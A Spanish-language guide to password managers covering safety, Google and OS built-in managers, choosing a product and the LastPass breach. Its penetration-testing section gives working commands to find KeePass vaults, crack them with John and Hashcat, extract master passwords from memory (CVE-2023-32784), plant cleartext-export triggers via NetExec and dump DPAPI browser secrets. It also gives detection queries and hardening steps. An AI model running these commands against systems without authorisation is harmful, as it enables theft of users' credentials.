---
title: "Gestor de contraseñas: qué es, cómo elegirlo y si es seguro"
description: "Gestor de contraseñas: qué es, cómo funciona, si es seguro y cómo elegir uno. Luego, los ataques reales, de KeePass a Chrome, y los pasos para empezar hoy."
image: /password-manager.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags: []
slug: gestor-de-contrasenas
keyword: gestor de contraseñas
ai_label: translated
---
Un **gestor de contraseñas** (*password manager*) es un programa que guarda todas tus contraseñas en una bóveda cifrada, genera otras nuevas y las introduce en los sitios por ti. Solo tienes que recordar una, la contraseña maestra, y cada cuenta tiene una distinta y larga. Es seguro para casi todo el mundo y mucho mejor que repetir la misma contraseña. Eso sí, tiene un punto débil claro: quien consiga la bóveda abierta, lo consigue todo. Aquí verás cómo funciona, cómo elegir uno y dónde está el de Google. Después, lo que suele faltar: cómo se ataca en un *penetration test* (una prueba de penetración simulada y autorizada) y qué cambia para ti.

## ¿Qué es un gestor de contraseñas y cómo funciona?

Imagina una caja fuerte con una hoja dentro para cada sitio: dirección, nombre de usuario y contraseña. La caja fuerte se llama *vault* (bóveda) y es un archivo cifrado. Solo se abre con la **contraseña maestra**, también llamada *master password*.

La contraseña maestra no se usa tal cual. Una función lenta a propósito, llamada KDF (función de derivación de clave), la convierte en la clave que abre la bóveda. Para ti la espera dura un instante. Para quien prueba millones de contraseñas, ese instante se repite en cada intento.

![Qué pasa cuando entras en un sitio](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDU2MCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtUw7ogfCBHZXN0b3IgZGUgY29udHJhc2XDsWFzIHwgU2l0aW8mcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQ29udHJhc2XDsWEgbWFlc3RyYSBvIGh1ZWxsYSZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBCw7N2ZWRhIGFiaWVydGEgZW4gdHUgZGlzcG9zaXRpdm8mcXVvdDssICZxdW90OzEgJmd0OyAzIHwgQWJyZSBsYSBww6FnaW5hIGRlIGFjY2VzbyZxdW90OywgJnF1b3Q7MiAmZ3Q7IDMgfCBEaXJlY2Npw7NuIGlndWFsOiByZWxsZW5hIGxhIGNvbnRyYXNlw7FhJnF1b3Q7LCAmcXVvdDshIDMgJmd0OyAyIHwgRGlyZWNjacOzbiBkaXN0aW50YTogbmluZ3VuYSBzdWdlcmVuY2lhJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjU2MCIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTAwIiB4Mj0iMTAxLjMzMyIgeTI9IjU0OCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDAiIHgyPSIyODAiIHkyPSI1NDgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjEwMCIgeDI9IjQ1OC42NjciIHkyPSI1NDgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSIzNC45ODcxIiB5PSIxMTQiIHdpZHRoPSIzMTEuMzU5IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjEzNiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gQ29udHJhc2XDsWEgbWFlc3RyYSBvIGh1ZWxsYTwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjE2MyIgeDI9IjI3NiIgeTI9IjE2MyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNzMuMTIxOSIgeT0iMTg3IiB3aWR0aD0iMjM1LjA5IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjIwOSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gQsOzdmVkYSBhYmllcnRhIGVuIHR1PC90ZXh0PgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjIzMiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+ZGlzcG9zaXRpdm88L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjI1OSIgeDI9IjEwNS4zMzMiIHkyPSIyNTkiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE0MC44ODQiIHk9IjI4MyIgd2lkdGg9IjI3OC4yMzIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMDUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIEFicmUgbGEgcMOhZ2luYSBkZSBhY2Nlc288L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIzMzIiIHgyPSI0NTQuNjY3IiB5Mj0iMzMyIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMjYuNTU4IiB5PSIzNTYiIHdpZHRoPSIyODUuNTUxIiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjM3OCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gRGlyZWNjacOzbiBpZ3VhbDogcmVsbGVuYSBsYTwvdGV4dD4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSI0MDEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPmNvbnRyYXNlw7FhPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSI0MjgiIHgyPSI0NTQuNjY3IiB5Mj0iNDI4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMjQuMDU0IiB5PSI0NTIiIHdpZHRoPSIyOTAuNTU4IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjQ3NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+NS4gRGlyZWNjacOzbiBkaXN0aW50YTogbmluZ3VuYTwvdGV4dD4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSI0OTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPnN1Z2VyZW5jaWE8L3RleHQ+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSI1MjQiIHgyPSIyODQiIHkyPSI1MjQiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5Uw7o8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkdlc3RvciBkZTwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjgxLjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPmNvbnRyYXNlw7FhczwvdGV4dD4KICA8cmVjdCB4PSIzNzcuMzMzIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj5TaXRpbzwvdGV4dD4KPC9zdmc+Cg==)

El último paso vale tanto como el cifrado. El programa compara la dirección real de la página con la guardada. Si has caído en una copia bien hecha, tú puedes picar, pero él normalmente no propone nada. Ese silencio es una señal: no copies la contraseña a mano.

Además de contraseñas, puede guardar *[passkeys](/es/articulos/passkey/)* (claves de acceso que sustituyen a la contraseña), tarjetas, notas y códigos de verificación.

## ¿Es seguro un gestor de contraseñas?

Sí, para la mayoría de la gente. El NCSC, el centro británico de ciberseguridad, los recomienda y también admite sus defectos: son un objetivo atractivo, ya han sido atacados con éxito y volverá a pasar.

La comparación correcta no es con la perfección, sino con lo que haces hoy:

| Situación | Sin gestor de contraseñas | Con gestor de contraseñas |
| --- | --- | --- |
| Se hackea un sitio en el que estás registrado | Si repetías la contraseña, prueban la misma combinación de usuario y contraseña en todas partes | Cambias una sola contraseña |
| Llegas a una página de acceso falsa | Decides tú a ojo | No propone la contraseña, porque la dirección es distinta |
| Un malware se ejecuta en tu ordenador | Roba lo que escribes y lo que guarda el navegador | Puede robarlo todo mientras la bóveda está abierta |
| Olvidas la contraseña | La restableces sitio por sitio | Si es la maestra, corres el riesgo de perder la bóveda |

La primera fila es el motivo para usarlo. Probar contraseñas robadas en otros sitios se llama credential stuffing y es uno de los ataques más baratos que existen. Para saber si las tuyas ya andan por ahí está [Have I Been Pwned](/es/articulos/have-i-been-pwned/).

La tercera fila es el límite real. Ningún gestor de contraseñas te salva en un ordenador que ya está infectado.

### El robo de las bóvedas de LastPass en 2022

Es el caso que conviene conocer antes de elegir. El 25 de agosto de 2022, LastPass comunicó una intrusión en su entorno de desarrollo. El 30 de noviembre comunicó una segunda, mucho más grave: los ladrones se habían llevado copias cifradas de las bóvedas de algunos clientes y otros datos personales.

Una bóveda cifrada robada no se abre sola, pero se puede atacar **sin límite de intentos y sin que nadie se dé cuenta**. Según los investigadores citados por KrebsOnSecurity, muchas víctimas de los robos de criptomonedas posteriores tenían tres cosas en común:

- una contraseña maestra débil;
- una cuenta antigua, protegida con menos iteraciones (las vueltas de la función lenta);
- la frase de recuperación de la cartera guardada en las notas.

En marzo de 2025, los investigadores federales estadounidenses escribieron en un documento judicial que habían llegado a la misma conclusión, en un robo de 150 millones de dólares. LastPass respondió que no tiene pruebas definitivas de esa relación.

La lección vale para cualquier producto: la bóveda puede acabar fuera, así que **la contraseña maestra tiene que aguantar sola**.

### ¿Y si olvido la contraseña maestra?

Depende del producto. Cuando solo tú tienes la clave, el servicio de soporte no puede volver a abrirte la bóveda. Antes de llenarla, busca la opción «recuperación» y prepara lo que ofrezca: código de recuperación, contacto de emergencia, hoja impresa. Guárdalo bajo llave, lejos del ordenador.

## ¿Dónde está el gestor de contraseñas de Google?

Ya está dentro de Chrome y Android: es el **gestor de contraseñas de Google** y no tienes que instalar nada. Si Chrome te preguntó «¿Quieres guardar la contraseña?» y dijiste que sí, ya lo estás usando.

| Dónde estás | Cómo se abre |
| --- | --- |
| Desde cualquier navegador | Ve a `passwords.google.com` e inicia sesión en tu cuenta |
| Chrome en el ordenador | Escribe `chrome://password-manager/settings` en la barra de direcciones |
| Chrome en el ordenador, desde el menú | Más, luego **Contraseñas y autocompletar**, luego **Gestor de contraseñas de Google** |
| Android | Ajustes, Google y después la opción del gestor de contraseñas. La ruta cambia según la marca |

Desde ahí ves las contraseñas guardadas, las editas, las exportas y lanzas la **Revisión de contraseñas**, que señala las que han aparecido en una filtración.

### ¿Es seguro el gestor de contraseñas de Google?

Es seguro, con matices: las contraseñas van cifradas durante el envío y en los servidores. Pero en el modo normal la clave está en tu cuenta de Google, y es Google quien la usa cuando necesitas tus contraseñas. Quien entre en tu cuenta puede llegar a todo.

Dos ajustes marcan la diferencia:

1. **Verificación en dos pasos** en la cuenta de Google, mejor con una *passkey* o una llave física.
2. **Cifrado en el dispositivo** (*on-device*), en los ajustes del gestor. La clave la tienes tú y Google no puede leer las contraseñas. Ojo: una vez activado, [no se puede quitar](https://support.google.com/accounts/answer/11350823?hl=es) y, si pierdes la clave, puedes perder también las contraseñas.

### ¿Para qué sirve el PIN del gestor de contraseñas de Google?

Sirve para usar tus passkeys en un dispositivo nuevo y demostrar que eres tú. Chrome te lo pide al guardar la primera passkey en un ordenador o en un iPhone. No es el PIN de la SIM ni la contraseña de Google.

Si lo has olvidado, abre Chrome en un dispositivo donde ya hayas usado el gestor, entra en sus ajustes y elige **Cambiar el PIN del gestor de contraseñas de Google**. Nadie puede decirte cuál era el anterior. Si no recuperas el PIN desde ningún dispositivo, solo queda borrar las passkeys y volver a crearlas sitio por sitio.

## Gestor de contraseñas en iPhone, Android y Windows

Cada sistema ya trae su propio gestor de contraseñas. Para empezar basta, siempre que el móvil tenga un bloqueo de pantalla serio.

- **iPhone, iPad y Mac**: desde iOS 18 y macOS Sequoia está la app **Contraseñas**. Guarda contraseñas, passkeys, Wi-Fi y códigos de verificación, y los pasa de un dispositivo a otro con el llavero de iCloud. En un PC llegas a ella con iCloud para Windows.
- **Android**: está el gestor de Google. En los Galaxy también encuentras **Samsung Pass**, que se desbloquea con biometría.
- **Windows**: Microsoft Password Manager está dentro de Edge y usa tu cuenta de Microsoft.

Si tienes un iPhone y un PC con Windows, o usas navegadores distintos, conviene un programa aparte que funcione en todas partes.

## Cómo elegir el mejor gestor de contraseñas para ti

No publicamos un ranking: no hemos probado todos los productos, y una lista de «los mejores» sin pruebas sería publicidad. Sí hay tres familias, y la adecuada se reconoce rápido.

| Tipo | Ejemplos | Sirve si | Punto débil |
| --- | --- | --- | --- |
| En el navegador o en el sistema | Google, Apple, Microsoft | Quieres empezar ya y te quedas en un solo ecosistema | Todo depende de esa cuenta |
| Aparte, con bóveda en la nube | Bitwarden, 1Password, Proton Pass, Keeper, NordPass | Usas dispositivos distintos o compartes con familia y compañeros | La bóveda está en los servidores de una empresa, que puede ser hackeada |
| Archivo en tu dispositivo | KeePassXC, KeePass | Quieres el control total | Las copias y la sincronización las haces tú |

Luego hazle estas preguntas a la web del fabricante. Si una respuesta no aparece, ya es información:

1. ¿El cifrado se hace en mi dispositivo y la empresa **no puede** leer la bóveda?
2. ¿También están cifrados las direcciones de los sitios y las notas, o solo las contraseñas?
3. ¿Qué KDF usa y con qué valores? **Argon2id** o PBKDF2 con cientos de miles de iteraciones son buenas respuestas. ¿Se actualizan las cuentas antiguas?
4. ¿Tiene verificación en dos pasos con passkey o llave física?
5. ¿Hay auditorías de seguridad externas publicadas completas?
6. ¿Puedo exportarlo todo e irme?
7. ¿Cómo contó el último incidente? Las fechas y los detalles valen más que el logo de «seguro».

Las mismas preguntas valen para Norton, Kaspersky, Avira y Bitdefender. Que venga incluido con el antivirus es cómodo, pero no es una prueba de seguridad.

### Gestor de contraseñas gratuito: cuáles son

Un gestor de contraseñas gratuito no tiene por qué ser peor. **KeePassXC** y **KeePass** son gratuitos y de código abierto. Los gestores de Google, Apple y Microsoft no piden suscripción. Varios servicios en línea, entre ellos **Bitwarden**, tienen un plan gratuito: revisa en su web si limita el número de dispositivos.

Descárgalo siempre desde la web del fabricante o la tienda oficial, escribiendo tú la dirección. Un falso gestor de contraseñas es la forma más fácil de entregar todas tus contraseñas de golpe.

## Cómo se ataca un gestor de contraseñas en una prueba de penetración

Casi nunca se rompe el cifrado. Se busca una bóveda olvidada, una contraseña maestra débil o un programa que ya está abierto. Todo lo que sigue se hace solo en sistemas propios o con autorización por escrito.

| Qué tengo en la mano | Camino | Qué obtengo |
| --- | --- | --- |
| Solo el archivo `.kdbx` | keepass2john, luego John o Hashcat | La contraseña maestra, si es débil |
| Un volcado de memoria con KeePass antiguo | CVE-2023-32784 | La contraseña maestra, salvo el primer carácter |
| Escritura en el perfil del usuario | Triggers de KeePass anteriores a la 2.54 | Exportación en claro en la siguiente apertura |
| Una sesión del usuario en Windows | Navegador y DPAPI | Contraseñas y cookies guardadas en el navegador |
| Solo la dirección de correo | Phishing | Contraseña maestra y sesión |

En el catálogo de MITRE ATT&CK es la técnica **T1555.005**, y la de los navegadores es T1555.003.

### Encontrar bóvedas de KeePass

KeePass es el caso típico en las empresas, porque la bóveda es un archivo normal: acaba en carpetas compartidas, copias de seguridad y adjuntos.

```bash
# Linux o un recurso compartido montado: bóvedas y archivos de clave
find /mnt/share -type f \( -iname '*.kdbx' -o -iname '*.kdb' -o -iname '*.keyx' -o -iname '*.key' \) 2>/dev/null
```

```powershell
# Windows: bóvedas, archivos de clave y configuración en las carpetas de los usuarios
Get-ChildItem C:\Users -Recurse -Force -Include *.kdbx,*.kdb,*.keyx,KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-Object FullName, LastWriteTime
```

Mira sobre todo `KeePass.config.xml`, en `AppData\Roaming\KeePass`: guarda las últimas bóvedas abiertas y el archivo de clave asociado. Te dice dónde buscar incluso cuando la bóveda está en un servidor.

Con una cuenta de administrador en la máquina, NetExec hace la misma búsqueda a distancia:

```bash
# Busca el proceso KeePass.exe y los archivos asociados
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_discover
```

Una fecha de modificación reciente significa bóveda en uso. Una que lleva años sin usarse puede contener contraseñas que nunca se cambiaron, así que también hay que revisarla.

### Crackear un archivo de KeePass con keepass2john y Hashcat

La bóveda contiene lo necesario para verificar una contraseña. `keepass2john`, incluido en la versión Jumbo de John the Ripper, lo extrae en una línea:

```bash
# De la bóveda a la línea que hay que crackear
keepass2john Vault.kdbx > vault.hash
# Si también has encontrado el archivo de clave, añádelo
keepass2john -k secret.keyx Vault.kdbx > vault.hash
# Primer intento con una lista de palabras
john --format=KeePass --wordlist=words.txt vault.hash
# Muestra el resultado
john --show vault.hash
```

Hemos creado una bóveda de prueba con KeePassXC y la contraseña `autumn2024`. John la encontró enseguida:

```text
Loaded 1 password hash (KeePass [AES/Argon2 512/512 AVX512F])
Cost 1 (t (rounds)) is 1000000 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
autumn2024       (Vault)
```

La línea que importa es `Cost 4`. Te dice qué KDF protege la bóveda, y de ahí depende la herramienta:

| Inicio de la línea | Formato | Hashcat |
| --- | --- | --- |
| `$keepass$*2*` | KDBX 3, KDF basada en AES | Tipo 13400 |
| `$keepass$*4*` con Argon2 | KDBX 4 | Tipo 34300, en las versiones recientes |
| `$keepass$*4*` con AES | KDBX 4 | Tipo 34301, en las versiones recientes |

```bash
# KDBX 3 con una lista; --username omite el nombre que pone keepass2john
hashcat -m 13400 --username vault.hash words.txt
# Palabra más año: prueba autumn2020, autumn2021 y así sucesivamente
hashcat -m 13400 --username vault.hash -a 6 base.txt '202?d'
```

El segundo comando encontró `autumn2024` partiendo de un archivo con solo dos palabras. Una estación del año más un año no es una contraseña maestra, aunque tenga diez caracteres. Las listas, reglas y máscaras se explican en la [guía de Hashcat](/es/articulos/hashcat/).

Lo que puede salir mal:

- **`Salt-value exception` en Hashcat**: la 6.2.6 responde así a una bóveda KDBX 4 con Argon2. Hace falta una versión más reciente o John, que en nuestra prueba la abrió.
- **Ningún resultado aunque la contraseña sea la correcta**: la bóveda usa un archivo de clave. Sin `-k` nuestra prueba falló; con el archivo de clave, tuvo éxito.
- **`john` no reconoce el formato KeePass**: tienes la versión básica de la distribución, hace falta la Jumbo.

### Leer la contraseña maestra de la memoria con CVE-2023-32784

KeePass 2 hasta la 2.53.1 dejaba en memoria un fragmento de texto por cada carácter escrito en el campo de la contraseña. Quien tenga un volcado (la copia de la memoria) reconstruye la contraseña maestra, salvo el primer carácter. Funciona incluso con la bóveda bloqueada y, a veces, después de cerrar el programa. Sirven el volcado del proceso, `pagefile.sys`, `hiberfil.sys` o la RAM completa.

```powershell
# Hace falta .NET; el volcado del proceso también se crea desde el Administrador de tareas
git clone https://github.com/vdohney/keepass-password-dumper
cd keepass-password-dumper
dotnet run C:\Lab\KeePass.DMP
```

En el resultado, mira los caracteres propuestos en cada posición: si hay más de uno, el usuario ha escrito más de una contraseña. El primer carácter se prueba a mano. No funciona si la contraseña se pegó, y KeePassXC no está implicado porque es otro programa. El fallo está corregido desde la versión 2.54. Para obtener y leer una imagen de la RAM, está la guía de Volatility 3.

### Abusar de los triggers de KeePass

Los *triggers* son automatismos: «cuando abro la bóveda, haz esto». Antes de la 2.54 estaban en la configuración del usuario. Quien podía escribir ese archivo añadía un trigger que exporta todo en claro en la siguiente apertura, sin conocer la contraseña. Es el caso CVE-2023-24055, que el fabricante rebate: para él, quien ya puede escribir en ese perfil ya tiene la partida ganada de todos modos.

```bash
# La ruta sale de keepass_discover; CHECK indica si ya hay un trigger malicioso
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CHECK KEEPASS_CONFIG_PATH="$CONFIG"
# Inserta el trigger de exportación, solo si lo contempla el encargo
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=ADD KEEPASS_CONFIG_PATH="$CONFIG"
# Quita el trigger y borra el archivo exportado
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CLEAN KEEPASS_CONFIG_PATH="$CONFIG"
```

La exportación es un archivo `export.xml` con todas las contraseñas de la empresa en claro, normalmente en `C:\Users\Public`. No lo dejes ahí ni un minuto: acuerda antes dónde guardarlo y termina siempre con `CLEAN`.

Desde la 2.54, los triggers solo valen si están en el archivo de configuración impuesto por el administrador. Si el usuario no puede escribir en la carpeta del programa, este camino está cerrado.

### Contraseñas guardadas en el navegador y DPAPI

En Windows, los navegadores basados en Chromium protegen las contraseñas con DPAPI, el servicio de Windows que cifra los secretos con la clave del usuario. El límite está en su propia lógica: un programa ejecutado **por ese usuario** puede pedirle a Windows que los descifre.

```bash
# Secretos protegidos con DPAPI en una máquina remota, incluidos los navegadores
nxc smb "$TARGET" -u "$USER" -p "$PASS" --dpapi
```

Hacen falta derechos de administrador local. En el resultado busca primero los accesos a VPN, correo y paneles de administración. Desde la sesión del usuario, el mismo trabajo se hace con SharpDPAPI y su SharpChrome.

Desde Chrome 127 hay una protección extra, **App-Bound Encryption**: un servicio con privilegios de sistema comprueba qué programa pide el dato. Empezó con las cookies. No hace imposible el robo, pero obliga al malware a conseguir privilegios altos o a inyectarse en Chrome, es decir, a hacerse notar.

### Infostealers: el robo más común

Un *infostealer* es un malware que en pocos segundos recoge contraseñas del navegador, cookies, carteras y archivos interesantes, y los envía a quien lo controla. Llega con programas crackeados, falsas actualizaciones y páginas que te piden pegar un comando.

Con un gestor de contraseñas aparte y **bloqueado** encuentra una bóveda cifrada. Con la bóveda abierta, o con un keylogger que registra la contraseña maestra, la protección se viene abajo. Por eso el bloqueo automático importa tanto como el cifrado. Y las cookies robadas abren cuentas sin pedir nada. Tras una infección, también hay que cerrar las sesiones.

### Phishing de la contraseña maestra

Una página copia el acceso del servicio y pide la contraseña maestra y el código. El cebo suele ser una alarma: «bóveda comprometida, verifica ya». Con un [proxy](/es/articulos/proxy/) como Evilginx, el atacante reenvía los datos al sitio real y se queda con la sesión, aunque exista el código de seis dígitos.

En una prueba autorizada se mide cuántas personas reportan el mensaje, y las contraseñas introducidas no se guardan. Para defenderse, la regla es una: la contraseña maestra solo se escribe en la aplicación o en la extensión, nunca en una página abierta desde un enlace. Las passkeys y las llaves físicas frenan este ataque, porque están ligadas a la dirección real. Los demás esquemas están en la guía de phishing.

### Clickjacking en las extensiones

En 2025, el investigador Marek Tóth demostró que una página maliciosa puede volver invisible el recuadro que la extensión inserta en el sitio. Crees estar cerrando un aviso de cookies y en realidad confirmas el relleno de datos. El boletín VU#516608 del CERT/CC confirma el problema en varios productos: recomienda actualizar el navegador y la extensión y, si hace falta, limitar el autorrelleno.

La base del ataque es la misma que la del clickjacking tradicional. Aquí, sin embargo, el recuadro forma parte de la página, así que las defensas contra los iframes no bastan.

## Cómo detectar un ataque a un gestor de contraseñas

La señal útil suele ser siempre la misma: un programa que no tiene nada que ver toca la bóveda, la configuración o el proceso.

| Qué buscar | Dónde | Por qué |
| --- | --- | --- |
| Un proceso que abre `KeePass.exe` para leer su memoria | Sysmon, evento 10 | Volcado o extracción de la clave |
| Creación de `.kdbx`, `.dmp` o `export.xml` en carpetas inusuales | Sysmon, evento 11 | Copia de la bóveda o exportación |
| Búsquedas de `*.kdbx` desde la línea de comandos | Sysmon, evento 1 | Búsqueda de bóvedas |
| Descifrado fallido en Chrome | Registro de Aplicación, origen Chrome, evento 257 | Otro programa intenta leer los datos |
| Acceso a la bóveda en la nube desde un dispositivo nuevo | Registro del servicio | Contraseña maestra o sesión robada |

```powershell
# Triggers que quedan en las configuraciones de los usuarios
Get-ChildItem C:\Users\*\AppData\Roaming\KeePass\KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-String -Pattern '<Trigger>'
# Comprobaciones fallidas de la protección de Chrome
Get-WinEvent -FilterHashtable @{LogName='Application'; ProviderName='Chrome'; Id=257} -ErrorAction SilentlyContinue
```

El primer comando debería quedar vacío. Si encuentra una línea, comprueba que ese trigger lo haya creado el usuario. El evento 257 también puede aparecer con un perfil movido a otro ordenador: es una pista, no una condena.

Una trampa sencilla: pon en un recurso compartido un archivo `.kdbx` falso, con un nombre creíble, y activa una alerta para quien lo abra. Nadie tiene motivo para abrirlo.

## Cómo proteger la bóveda de contraseñas

Para ti, por orden de importancia:

1. **Contraseña maestra larga y solo tuya.** Seis palabras elegidas al azar por un programa, no una frase conocida.
2. **Verificación en dos pasos** en la cuenta del gestor y en el correo que sirve para recuperarla.
3. **Bloqueo automático** a los pocos minutos y al cerrar el portátil.
4. **Actualizaciones** del programa, la extensión y el navegador.
5. **Nada de frases de recuperación** de carteras de criptomonedas dentro de la bóveda.
6. **Una copia de seguridad** de la bóveda, cifrada, en un soporte desconectado.

